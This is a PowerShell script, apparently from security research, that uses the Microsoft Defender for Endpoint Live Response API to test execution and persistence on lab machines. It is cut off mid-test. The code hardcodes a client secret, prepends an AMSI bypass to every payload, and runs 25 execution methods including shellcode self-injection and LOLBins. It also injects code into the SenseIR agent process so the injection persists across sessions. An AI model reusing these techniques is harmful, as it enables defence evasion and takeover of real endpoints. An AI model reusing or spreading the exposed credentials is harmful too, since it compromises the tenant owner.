# ============================================================
# ITER17D - 3 Consolidated Tests on 3 Machines
# A: Direct Command Execution Stress (25 methods + 5 delivery variants)
# B: Cross-Session Persistence (breakaway/inject + reuse cycle)
# C: Cross-Reboot Persistence (DLL sideload + reuse cycle)
# All with context verification + permissions
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$baseUri   = 'https://api.securitycenter.microsoft.com'

$allMachines = @{
    ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
    ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
    ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
}

Write-Host "=== ITER17D ==="
Write-Host "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# ============================================================
# AUTH + HELPERS
# ============================================================
$tokenBody = @{ grant_type='client_credentials'; client_id=$appId; client_secret=$secret; scope='https://api.securitycenter.microsoft.com/.default' }
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Host "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Host "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$code, [int]$timeout=300)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Write-Host "[$testName] B64=$([math]::Round($b64.Length/1024,1))KB"
    $body = @{
        Comment  = "i17d_$testName"
        Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64}) })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Host "[$testName] ACTIVE - cancel+wait"
                try {
                    $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers
                    foreach ($a in $acts.value) { Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
                } catch {}
                Start-Sleep 30
            } else { Write-Host "[$testName] ERR: $_"; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

function Run-LR {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$body, [int]$timeout=300, [int]$resultIdx=0)
    Ensure-Token
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Host "[$testName] ACTIVE - cancel+wait"
                try {
                    $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers
                    foreach ($a in $acts.value) { Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
                } catch {}
                Start-Sleep 30
            } else { Write-Host "[$testName] ERR: $_"; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$resultIdx)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

function Run-AH {
    param([string]$label, [string]$query)
    Ensure-Token
    try {
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$query}|ConvertTo-Json)
        Write-Host "`n--- AH: $label ($($r.Results.Count) rows) ---"
        foreach ($row in $r.Results) { Write-Host "  $($row | ConvertTo-Json -Compress)" }
    } catch { Write-Host "AH_$label ERR: $_" }
}

$results = @{}

# ============================================================
# PHASE 0: FIND MACHINES + ASSIGN (via AH DeviceInfo — more reliable than Machine API)
# ============================================================
Write-Host "`n--- CHECKING MACHINES (via AH) ---"

function Check-MachinesAH {
    Ensure-Token
    $nameList = ($allMachines.Keys | Sort-Object | ForEach-Object { "'$_.ballpit.int'" }) -join ','
    $q = "DeviceInfo | where DeviceName in ($nameList) or DeviceName in ('ws1','ws2','ws3') | summarize LastSeen=max(Timestamp) by DeviceName | extend MinAgo=datetime_diff('minute', now(), LastSeen) | order by MinAgo asc"
    try {
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$q}|ConvertTo-Json)
        $found = @{}
        foreach ($row in $r.Results) {
            $dn = $row.DeviceName -replace '\.ballpit\.int$',''
            $ago = [int]$row.MinAgo
            if ($allMachines.ContainsKey($dn)) {
                Write-Host "  $dn : ${ago}min ago (AH)"
                if ($ago -lt 60) { $found[$dn] = $allMachines[$dn] }
            }
        }
        return $found
    } catch { Write-Host "  AH ERR: $_"; return @{} }
}

$onlineMachines = Check-MachinesAH
Write-Host "ONLINE: $($onlineMachines.Keys -join ', ') ($($onlineMachines.Count))"

if ($onlineMachines.Count -lt 1) {
    Write-Host "NO MACHINES - polling every 2min for 20min..."
    for ($poll = 1; $poll -le 10; $poll++) {
        Start-Sleep 120
        $onlineMachines = Check-MachinesAH
        Write-Host "  Poll $poll : $($onlineMachines.Count) online ($($onlineMachines.Keys -join ','))"
        if ($onlineMachines.Count -ge 1) { break }
    }
}

$wsPool = [string[]]@($onlineMachines.Keys | Sort-Object)
Write-Host "POOL: $($wsPool -join ',') count=$($wsPool.Count)"
if ($wsPool.Count -eq 0) { Write-Host "NO MACHINES ONLINE"; exit 1 }

if ($wsPool.Count -ge 3) {
    $machA = $wsPool[0]; $machAId = $onlineMachines[$machA]
    $machB = $wsPool[1]; $machBId = $onlineMachines[$machB]
    $machC = $wsPool[2]; $machCId = $onlineMachines[$machC]
} elseif ($wsPool.Count -eq 2) {
    $machA = $wsPool[0]; $machAId = $onlineMachines[$machA]
    $machB = $wsPool[1]; $machBId = $onlineMachines[$machB]
    $machC = $machA; $machCId = $machAId
    Write-Host "NOTE: 2 machines - A+C share $machA"
} else {
    $machA = $wsPool[0]; $machAId = $onlineMachines[$machA]
    $machB = $machA; $machBId = $machAId
    $machC = $machA; $machCId = $machAId
    Write-Host "NOTE: 1 machine - all sequential on $machA"
}

Write-Host "TEST A: $machA ($machAId)"
Write-Host "TEST B: $machB ($machBId)"
Write-Host "TEST C: $machC ($machCId)"

# Cancel active sessions
foreach ($mid in @($machAId, $machBId, $machCId) | Sort-Object -Unique) {
    Ensure-Token
    try {
        $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$mid' and status eq 'InProgress'" -Headers $script:headers
        foreach ($a in $acts.value) { Write-Host "  Cancel $($a.id)"; Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
    } catch {}
}
Start-Sleep 10

# AMSI bypass prefix
$amsi = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI_BYPASS: Context zeroed"}}catch{Write-Output "AMSI_ERR: $_"}
'@

# ##############################################################
# TEST A: DIRECT COMMAND EXECUTION STRESS [$machA]
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST A: DIRECT EXECUTION STRESS [$machA]"
Write-Host "######################################################"

$a1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== EXEC_STRESS_TEST ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"

# Context baseline
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$gp = Get-CimInstance Win32_Process -Filter "ProcessId=$ppid" -EA SilentlyContinue
if ($gp) { $gpP = Get-Process -Id $gp.ParentProcessId -EA SilentlyContinue; Write-Output "GRANDPARENT: $($gpP.ProcessName) PID=$($gp.ParentProcessId)" }
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn"
Write-Output "BOOT: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
Write-Output "POLICY: $(Get-ExecutionPolicy)"
try { $rt = (Get-MpPreference -EA Stop).DisableRealtimeMonitoring; Write-Output "RT_DISABLED: $rt" } catch {}
try { $tp = (Get-MpComputerStatus -EA Stop).IsTamperProtected; Write-Output "TAMPER: $tp" } catch {}

Write-Output "`n--- 25 EXEC METHODS ---"

# M01: Direct PS
Write-Output "M01_DIRECT: OK pid=$PID"

# M02: ScriptBlock::Create
$sb=[ScriptBlock]::Create('Write-Output "M02_SCRIPTBLOCK: OK"'); & $sb

# M03: IEX
Invoke-Expression 'Write-Output "M03_IEX: OK"'

# M04: cmd.exe /c
$m4=cmd.exe /c "echo M04_CMD: OK" 2>&1; Write-Output $m4

# M05: Nested powershell.exe
$m5=powershell.exe -NoP -C "Write-Output 'M05_NESTED: OK'" 2>&1; Write-Output $m5

# M06: .NET Process::Start
try {
    $psi6=[Diagnostics.ProcessStartInfo]@{FileName='cmd.exe';Arguments='/c echo M06_DOTNET: OK';RedirectStandardOutput=$true;UseShellExecute=$false;CreateNoWindow=$true}
    $p6=[Diagnostics.Process]::Start($psi6); Write-Output $p6.StandardOutput.ReadToEnd().Trim(); $p6.WaitForExit()
} catch { Write-Output "M06_ERR: $_" }

# M07: WMI Create (PID only, no file)
try {
    $m7r=([wmiclass]"Win32_Process").Create("cmd.exe /c echo M07")
    Write-Output "M07_WMI: pid=$($m7r.ProcessId) ret=$($m7r.ReturnValue)"
} catch { Write-Output "M07_ERR: $_" }

# M08: Start-Process (stdout redirect)
try {
    $psi8=[Diagnostics.ProcessStartInfo]@{FileName='cmd.exe';Arguments='/c echo M08_START: OK';RedirectStandardOutput=$true;UseShellExecute=$false;CreateNoWindow=$true}
    $p8=[Diagnostics.Process]::Start($psi8); Write-Output $p8.StandardOutput.ReadToEnd().Trim(); $p8.WaitForExit()
} catch { Write-Output "M08_ERR: $_" }

# M09: EncodedCommand
$m9b=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "M09_ENCODED: OK"'))
$m9=powershell.exe -NoP -EncodedCommand $m9b 2>&1; Write-Output $m9

# M10: Add-Type Reflection (C# compile)
try {
    Add-Type -TypeDefinition 'public class M10T{public static string R(){return "M10_REFLECTION: OK";}}' -Language CSharp
    Write-Output ([M10T]::R())
} catch { Write-Output "M10_ERR: $_" }

# M11: Dot-source inline
try { . { Write-Output "M11_DOTSOURCE: OK" } } catch { Write-Output "M11_ERR: $_" }

# M12: Invoke-Command
try { Invoke-Command -ScriptBlock { Write-Output "M12_INVOKE: OK" } } catch { Write-Output "M12_ERR: $_" }

# M13: WScript.Shell COM
try {
    $ws=New-Object -ComObject WScript.Shell
    $e13=$ws.Exec("cmd.exe /c echo M13_COM: OK")
    Write-Output $e13.StdOut.ReadAll().Trim()
} catch { Write-Output "M13_ERR: $_" }

# M14: PowerShell Runspace
try {
    $ps14=[PowerShell]::Create()
    $ps14.AddScript('"M14_RUNSPACE: OK"')|Out-Null
    $r14=$ps14.Invoke()
    Write-Output "M14_RUNSPACE: $($r14[0])"
    $ps14.Dispose()
} catch { Write-Output "M14_ERR: $_" }

# M15: CIM method
try {
    $m15r=Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd.exe /c echo M15'} -EA Stop
    Write-Output "M15_CIM: pid=$($m15r.ProcessId) ret=$($m15r.ReturnValue)"
} catch { Write-Output "M15_ERR: $_" }

# M16: Start-Job
try {
    $j16=Start-Job -ScriptBlock {"M16_JOB: OK"}
    $r16=$j16|Wait-Job -Timeout 10|Receive-Job
    Write-Output $r16
    Remove-Job $j16 -Force -EA SilentlyContinue
} catch { Write-Output "M16_ERR: $_" }

# M17: Second Add-Type
try {
    $m17t=Add-Type -TypeDefinition 'public class M17R{public static string R(){return "M17_ADDTYPE2: OK";}}' -PassThru
    Write-Output ($m17t::R())
} catch { Write-Output "M17_ERR: $_" }

# M18: Timer event (async in-memory)
try {
    $t18=New-Object Timers.Timer -Property @{Interval=100;AutoReset=$false}
    Register-ObjectEvent $t18 Elapsed -Action {}|Out-Null
    $t18.Start(); Start-Sleep 1
    Write-Output "M18_EVENT: triggered"
    Unregister-Event * -EA SilentlyContinue
} catch { Write-Output "M18_ERR: $_" }

# M19: NtCreateThreadEx self-inject (shellcode in own process)
try {
    $m19s=@"
using System;using System.Runtime.InteropServices;
public class N19{
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAlloc(IntPtr a,uint s,uint t,uint p);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int c,IntPtr o,IntPtr h,IntPtr s,IntPtr r,bool u,uint a0,uint b0,uint c0,IntPtr d);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint m);
[DllImport("kernel32.dll")]public static extern bool VirtualFree(IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
    Add-Type -TypeDefinition $m19s
    $a19=[N19]::VirtualAlloc([IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x40)
    $sc19=[byte[]]@(0x90)*60+@(0xC3)
    [Runtime.InteropServices.Marshal]::Copy($sc19,0,$a19,$sc19.Length)
    $th19=[IntPtr]::Zero
    $st19=[N19]::NtCreateThreadEx([ref]$th19,[int]0x1FFFFF,[IntPtr]::Zero,[N19]::GetCurrentProcess(),$a19,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
    [N19]::WaitForSingleObject($th19,[uint32]5000)|Out-Null
    [N19]::CloseHandle($th19)|Out-Null
    [N19]::VirtualFree($a19,[uint32]0,[uint32]0x8000)|Out-Null
    Write-Output "M19_NTCRT_SELF: OK status=$($st19)"
} catch { Write-Output "M19_ERR: $_" }

# M20: DynamicMethod IL Emit (JIT bytecode)
try {
    $dm=New-Object Reflection.Emit.DynamicMethod('M20',[string],[type[]]@(),[object].Module)
    $il=$dm.GetILGenerator()
    $il.Emit([Reflection.Emit.OpCodes]::Ldstr,"M20_IL_EMIT: OK")
    $il.Emit([Reflection.Emit.OpCodes]::Ret)
    $del=$dm.CreateDelegate([Func[string]])
    Write-Output ($del.Invoke())
} catch { Write-Output "M20_ERR: $_" }

# M21: RunspacePool
try {
    $pool=[Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1,1)
    $pool.Open()
    $ps21=[PowerShell]::Create()
    $ps21.RunspacePool=$pool
    $ps21.AddScript('"M21_POOL: OK"')|Out-Null
    $r21=$ps21.Invoke()
    Write-Output "M21_POOL: $($r21[0])"
    $ps21.Dispose();$pool.Close()
} catch { Write-Output "M21_ERR: $_" }

# M22: wmic.exe LOLBin
try {
    $m22=wmic.exe process call create "cmd.exe /c echo M22" 2>&1|Out-String
    $pid22=if($m22-match'ProcessId\s*=\s*(\d+)'){$Matches[1]}else{"?"}
    Write-Output "M22_WMIC: pid=$pid22"
} catch { Write-Output "M22_ERR: $_" }

# M23: mshta.exe LOLBin
try {
    $p23=[Diagnostics.Process]::Start("mshta.exe",'vbscript:Execute("Close")')
    $p23.WaitForExit(5000)|Out-Null
    Write-Output "M23_MSHTA: exit=$($p23.ExitCode) pid=$($p23.Id)"
} catch { Write-Output "M23_ERR: $_" }

# M24: Env var IEX
try {
    $env:M24='Write-Output "M24_ENV_IEX: OK"'
    Invoke-Expression $env:M24
    Remove-Item env:M24 -EA SilentlyContinue
} catch { Write-Output "M24_ERR: $_" }

# M25: CSharpCodeProvider in-memory
try {
    $pv=[Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp=[CodeDom.Compiler.CompilerParameters]::new()
    $cp.GenerateInMemory=$true
    $cr=$pv.CompileAssemblyFromSource($cp,'public class M25A{public static string R(){return "M25_CSHARP: OK";}}')
    Write-Output ($cr.CompiledAssembly.GetType("M25A").GetMethod("R").Invoke($null,@()))
} catch { Write-Output "M25_ERR: $_" }

# Post-context verify
Write-Output "`n--- POST_CONTEXT ---"
Write-Output "PID: $PID USER: $(whoami) LANG: $($ExecutionContext.SessionState.LanguageMode)"
$postPriv=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $postPriv CHANGED: $($postPriv-ne$privEn)"
Write-Output "*** EXEC_STRESS_COMPLETE ***"
'@
$results['A1_MEGA'] = Run-B64 -testName 'A1_MEGA' -machineId $machAId -machineName $machA -code $a1_code -timeout 300

# ---- LR DELIVERY VARIANTS ----
Write-Host "`n--- DELIVERY VARIANTS ---"

# A2: Args-only (scriptless, raw Args via st3_argsforbidden.ps1)
$a2_args = 'CHARS: $"<>\|,.:;' + "'" + '` pid=$PID host=$(hostname)'
$a2_body = @{
    Comment = "i17d_A2_ARGS"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_argsforbidden.ps1'},@{key='Args';value=$a2_args}) })
} | ConvertTo-Json -Depth 10
$results['A2_ARGS'] = Run-LR -testName 'A2_ARGS' -machineId $machAId -machineName $machA -body $a2_body

# A3: Multi-command API (2x RunScript in single call)
$a3_c1 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "A3_CMD1: OK host=$(hostname) pid=$PID"'))
$a3_c2 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "A3_CMD2: OK host=$(hostname) pid=$PID"'))
$a3_body = @{
    Comment = "i17d_A3_MULTI"
    Commands = @(
        @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$a3_c1}) },
        @{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$a3_c2}) }
    )
} | ConvertTo-Json -Depth 10
$results['A3_MULTI'] = Run-LR -testName 'A3_MULTI' -machineId $machAId -machineName $machA -body $a3_body
if ($results['A3_MULTI'].ActionId) {
    try {
        Ensure-Token
        $dl2 = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($results['A3_MULTI'].ActionId)/GetLiveResponseResultDownloadLink(index=1)" -Headers $script:headers
        $raw2 = (Invoke-WebRequest -Uri $dl2.value -UseBasicParsing).Content
        if ($raw2 -is [byte[]]) { $raw2 = [System.Text.Encoding]::UTF8.GetString($raw2) }
        if ($raw2.Length -gt 20 -and $raw2[0] -eq '{') { $p2=$raw2|ConvertFrom-Json; $out2=$p2.script_output -replace '\\n',"`n" -replace '\\u0000','' } else { $out2=$raw2 }
        Write-Host "A3_CMD2: $out2"
    } catch { Write-Host "A3_CMD2_ERR: $_" }
}

# A4: Cross-script (random library .ps1 as wrapper)
Ensure-Token
try {
    $libFiles = Invoke-RestMethod -Uri "$baseUri/api/libraryfiles" -Headers $script:headers
    $crossScript = ($libFiles.value | Where-Object { $_.fileName -like '*.ps1' -and $_.fileName -ne 'st3_b64exec.ps1' -and $_.fileName -ne 'st3_argsforbidden.ps1' } | Get-Random)
    if ($crossScript) {
        Write-Host "A4: Using $($crossScript.fileName) by $($crossScript.createdBy)"
        $a4_body = @{
            Comment = "i17d_A4_CROSS"
            Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value=$crossScript.fileName},@{key='Args';value='A4_CROSS: OK'}) })
        } | ConvertTo-Json -Depth 10
        $results['A4_CROSS'] = Run-LR -testName 'A4_CROSS' -machineId $machAId -machineName $machA -body $a4_body
    } else { Write-Host "A4: no .ps1 in library" }
} catch { Write-Host "A4_ERR: $_" }

# A5: .py extension (SenseIR wraps as .ps1)
$a5_body = @{
    Comment = "i17d_A5_PY"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='test14.py'},@{key='Args';value='Write-Output "A5_PY: OK pid=$PID host=$(hostname)"'}) })
} | ConvertTo-Json -Depth 10
$results['A5_PY'] = Run-LR -testName 'A5_PY' -machineId $machAId -machineName $machA -body $a5_body

# A6: .txt extension (SenseIR wraps as .ps1)
$a6_body = @{
    Comment = "i17d_A6_TXT"
    Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='test14.txt'},@{key='Args';value='Write-Output "A6_TXT: OK pid=$PID host=$(hostname)"'}) })
} | ConvertTo-Json -Depth 10
$results['A6_TXT'] = Run-LR -testName 'A6_TXT' -machineId $machAId -machineName $machA -body $a6_body

Write-Host "`n=== TEST A COMPLETE ==="

# ##############################################################
# TEST B: CROSS-SESSION PERSISTENCE [$machB]
# Breakaway spawn → inject → session gap → verify alive → reuse
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST B: CROSS-SESSION PERSISTENCE [$machB]"
Write-Host "######################################################"

$b1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== SESSION_1 ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"

$sig=@"
using System;using System.Text;using System.Runtime.InteropServices;
public class B17{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern int GetLastError();
[DllImport("kernel32.dll")]public static extern bool IsProcessInJob(IntPtr h,IntPtr j,out bool r);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
Add-Type -TypeDefinition $sig
Write-Output "ADD_TYPE: OK"

# Check if we're in a job object
$inJob=$false
[B17]::IsProcessInJob([B17]::GetCurrentProcess(),[IntPtr]::Zero,[ref]$inJob)|Out-Null
Write-Output "IN_JOB: $inJob"

# SenseIR parent probe
Write-Output "`n--- PARENT_PROBE ---"
foreach($m in @(@{N='ALL_ACCESS';V=[uint32]0x1FFFFF},@{N='SUSPEND_TERM';V=[uint32]0x801},@{N='QUERY_LIMITED';V=[uint32]0x1000})){
    $h=[B17]::OpenProcess($m.V,$false,$ppid);$ok=$h-ne[IntPtr]::Zero
    Write-Output "  SENSEIR.$($m.N): $(if($ok){'OK'}else{'DENIED'})"
    if($ok){[B17]::CloseHandle($h)|Out-Null}
}

# SELF-PARENT INJECTION — inject into SenseIR (persists across LR sessions)
# SenseIR is our parent, always-running, survives session end
# Confirmed ALL_ACCESS in iter12/13 on Win10 (PPL=0x00 machines)
$targetPid=$ppid; $method='SENSEIR_PARENT'
Write-Output "`n--- SELF_PARENT_INJECT: SenseIR PID=$ppid ---"

$allocAddr=0
$hProc=[B17]::OpenProcess([uint32]0x1F0FFF,$false,$ppid)
$oErr=[B17]::GetLastError()
Write-Output "OPEN_SENSEIR: h=$hProc err=$oErr"

if($hProc-ne[IntPtr]::Zero){
    $alloc=[B17]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
    Write-Output "ALLOC: $alloc"
    if($alloc-ne[IntPtr]::Zero){
        # NOP sled + I17 marker (0x49,0x31,0x37) + RET
        $sc=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc[$i]=0x90}
        $sc[60]=0x49;$sc[61]=0x31;$sc[62]=0x37;$sc[63]=0xC3
        $w=[IntPtr]::Zero
        $wOk=[B17]::WriteProcessMemory($hProc,$alloc,$sc,[uint32]64,[ref]$w)
        Write-Output "WRITE: ok=$wOk"
        $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
        [B17]::ReadProcessMemory($hProc,$alloc,$rb,[uint32]64,[ref]$rr)|Out-Null
        $match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
        Write-Output "VERIFY: match=$match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
        $oldP=[uint32]0
        [B17]::VirtualProtectEx($hProc,$alloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null
        $ntTh=[IntPtr]::Zero
        $ntSt=[B17]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
        Write-Output "NTCRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"
        if($ntTh-ne[IntPtr]::Zero){
            $wait=[B17]::WaitForSingleObject($ntTh,[uint32]5000)
            Write-Output "WAIT: $wait (0=OK)"
            [B17]::CloseHandle($ntTh)|Out-Null
        }
        $allocAddr=$alloc.ToInt64()
